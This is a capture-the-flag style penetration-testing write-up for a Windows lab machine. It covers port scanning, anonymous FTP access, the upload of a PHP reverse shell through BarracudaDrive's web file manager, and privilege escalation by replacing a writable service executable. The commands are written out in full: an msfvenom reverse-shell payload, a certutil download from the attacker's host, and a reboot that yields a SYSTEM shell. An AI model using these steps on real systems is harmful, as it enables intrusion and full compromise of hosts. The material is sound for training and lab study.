## Initial Foothold

Port scan `192.168.139.156`
```
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc?
139/tcp   open  netbios-ssn?
445/tcp   open  microsoft-ds?
3306/tcp  open  mysql         MariaDB 10.3.24 or later (unauthorized)
5040/tcp  open  unknown
8000/tcp  open  http-alt      BarracudaServer.com (Windows)
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 200 OK
|     Date: Sun, 13 Dec 2026 14:32:09 GMT
|     Server: BarracudaServer.com (Windows)
|_    Connection: Close
| http-methods: 
|   Supported Methods: OPTIONS GET HEAD PROPFIND PUT COPY DELETE MOVE MKCOL PROPPATCH LOCK UNLOCK POST
|_  Potentially risky methods: PROPFIND PUT COPY DELETE MOVE MKCOL PROPPATCH LOCK UNLOCK
|_http-server-header: BarracudaServer.com (Windows)
|_http-open-proxy: Proxy might be redirecting requests
|_http-favicon: Unknown favicon MD5: FDF624762222B41E2767954032B6F1FF
| http-webdav-scan: 
|   Allowed Methods: OPTIONS, GET, HEAD, PROPFIND, PUT, COPY, DELETE, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK
|   Server Date: Sun, 13 Dec 2026 14:32:15 GMT
|   WebDAV type: Unknown
|_  Server Type: BarracudaServer.com (Windows)
|_http-title: Home
30021/tcp open  ftp           FileZilla ftpd 0.9.41 beta
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -r--r--r-- 1 ftp ftp            536 Nov 03  2020 .gitignore
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 app
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 bin
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 config
| -r--r--r-- 1 ftp ftp            130 Nov 03  2020 config.ru
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 db
| -r--r--r-- 1 ftp ftp           1750 Nov 03  2020 Gemfile
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 lib
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 log
| -r--r--r-- 1 ftp ftp             66 Nov 03  2020 package.json
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 public
| -r--r--r-- 1 ftp ftp            227 Nov 03  2020 Rakefile
| -r--r--r-- 1 ftp ftp            374 Nov 03  2020 README.md
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 test
| drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 tmp
|_drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 vendor
|_ftp-bounce: bounce working!
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
33033/tcp open  unknown
| fingerprint-strings: 
|   GenericLines: 
|_    HTTP/1.1 400 Bad Request
44330/tcp open  unknown
| ssl-cert: Subject: commonName=server demo 1024 bits/organizationName=Real Time Logic/stateOrProvinceName=CA/countryName=US
| Issuer: commonName=demo CA/organizationName=Real Time Logic/stateOrProvinceName=CA/countryName=US
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: md5WithRSAEncryption
| Not valid before: 2009-08-27T14:40:47
| Not valid after:  2019-08-25T14:40:47
| MD5:     3dd3 7bf7 464d a77b 6d04 f44c 154b 7563
| SHA-1:   3dc2 5fc6 a16f 1c51 8eee 45ce 80cf b35e 7f92 ebbe
|_SHA-256: 058d b093 c666 8f67 33df da17 a37b 75c2 15c1 49b9 3533 31ac a29c 8f20 49eb 402c
|_ssl-date: 2026-12-13T14:34:16+00:00; 0s from scanner time.
45332/tcp open  unknown
45443/tcp open  unknown
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown

```
Ports
- 135, 445 (smb) - failed enumeration on smb
```
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ smbclient -L //192.168.111.127/ -N                                                                                    
session setup failed: NT_STATUS_ACCESS_DENIED
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ enum4linux-ng 192.168.111.127 -A -Gm -R -t 15                   
ENUM4LINUX - next generation (v1.3.10)
```
- 3306 (mysql) -  failed login
```
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ mysql -u root -p -h 192.168.111.127 --skip-ssl
Enter password: 
ERROR 1130 (HY000): Host '192.168.45.161' is not allowed to connect to this MariaDB server
```
- 30021 (ftp) - get a bunch of files with not much info
```
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ ftp anonymous@192.168.111.127 -p 30021
Connected to 192.168.111.127.
220-FileZilla Server version 0.9.41 beta
220-written by Tim Kosse (Tim.Kosse@gmx.de)
220 Please visit http://sourceforge.net/projects/filezilla/
331 Password required for anonymous
Password: 
230 Logged on
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||49944|)
150 Connection accepted
-r--r--r-- 1 ftp ftp            536 Nov 03  2020 .gitignore
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 app
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 bin
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 config
-r--r--r-- 1 ftp ftp            130 Nov 03  2020 config.ru
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 db
-r--r--r-- 1 ftp ftp           1750 Nov 03  2020 Gemfile
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 lib
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 log
-r--r--r-- 1 ftp ftp             66 Nov 03  2020 package.json
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 public
-r--r--r-- 1 ftp ftp            227 Nov 03  2020 Rakefile
-r--r--r-- 1 ftp ftp            374 Nov 03  2020 README.md
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 test
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 tmp
drwxr-xr-x 1 ftp ftp              0 Nov 03  2020 vendor
226 Transfer OK
ftp> mget *
```

- 8000 (web) - BarracudaDrive webpage
We configure the admin page and login. Going to about, we see BarracudaDrive 6.5 as the version listed. A quick vulnerability check on this version revealed **CVE-2020–23834**, which relates to **Insecure Service File Permission**, potentially leading to **Local Privilege Escalation**.

Under Web File Server, go into C drive. And we find `/xampp/htdocs` which could be the webserver.
We uploaded the pentestmonkey reverse php file.
However the reverse shell is not found at:
`http://192.168.111.127:8000/shell.php`

We found out there are other web ports at 44330, 45332 and 45443. We can navigate here to execute the php reverse shell
```
http://192.168.111.127:45332/shell.php
```

Made a mistake. PHP for pentestmonkey only really works on linux. Instead uploaded PHP for ivan
```
http://192.168.111.127:45332/php-ivan.php
```

Obtain reverse shell.
## Privesc

```
C:\Users\Jerren\Desktop>whoami /all

USER INFORMATION
----------------

User Name     SID                                          
============= =============================================
medjed\jerren S-1-5-21-242175207-3260895204-4250494957-1003


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes                                        
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

SeShutdownPrivilege meaning it is most likely the exploit we found earlier as we need to shutdown at some point.

Basic enumeration following the exploit. It shows bd is modifiable by Authenticated Users and jerren is part of that group. Service is also on AUTO_START which means we need to shutdown and the service will auto start up. 
```
C:\Users\Jerren\Desktop>icacls C:\bd
C:\bd BUILTIN\Administrators:(I)(OI)(CI)(F)
      NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
      BUILTIN\Users:(I)(OI)(CI)(RX)
      NT AUTHORITY\Authenticated Users:(I)(M)
      NT AUTHORITY\Authenticated Users:(I)(OI)(CI)(IO)(M)

C:\Users\Jerren\Desktop>icacls C:\bd\bd.exe
C:\bd\bd.exe BUILTIN\Administrators:(I)(F)
             NT AUTHORITY\SYSTEM:(I)(F)
             BUILTIN\Users:(I)(RX)
             NT AUTHORITY\Authenticated Users:(I)(M)

C:\Users\Jerren\Desktop>sc qc bd
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: bd
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : "C:\bd\bd.exe"
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : BarracudaDrive ( bd ) service
        DEPENDENCIES       : Tcpip
        SERVICE_START_NAME : LocalSystem

```

We create a reverse shell executable with the same name and replace the old exe. Then we run a shutdown reboot.
```
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.161 LPORT=44330 -f exe -o bd.exe     
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: bd.exe

┌──(kali㉿kali)-[~/offsec/medjed]
└─$ python -m http.server 80                                                                   
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.111.127 - - [13/Dec/2026 10:16:16] "GET /bd.exe HTTP/1.1" 200 -
192.168.111.127 - - [13/Dec/2026 10:16:16] "GET /bd.exe HTTP/1.1" 200 -

#On Windows target machine
C:\bd>move bd.exe bd.service.exe
        1 file(s) moved.
C:\bd>certutil -urlcache -f http://192.168.45.161/bd.exe bd.exe
C:\bd>shutdown /r
```

Shell caught on port 44330.
```
┌──(kali㉿kali)-[~/offsec/medjed]
└─$ penelope -p 44330       
[+] Listening for reverse shells on 0.0.0.0:44330 -> 127.0.0.1 • 10.0.2.130 • 172.18.0.1 • 172.17.0.1 • 192.168.45.161
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => MEDJED 192.168.111.127 Microsoft_Windows_10_Pro-x64-based_PC 👤 nt authority\system 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/MEDJED~192.168.111.127-Microsoft_Windows_10_Pro-x64-based_PC/2026_12_13-10_17_59-103-nt authority\system.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
C:\WINDOWS\system32>whoami
whoami
nt authority\system
```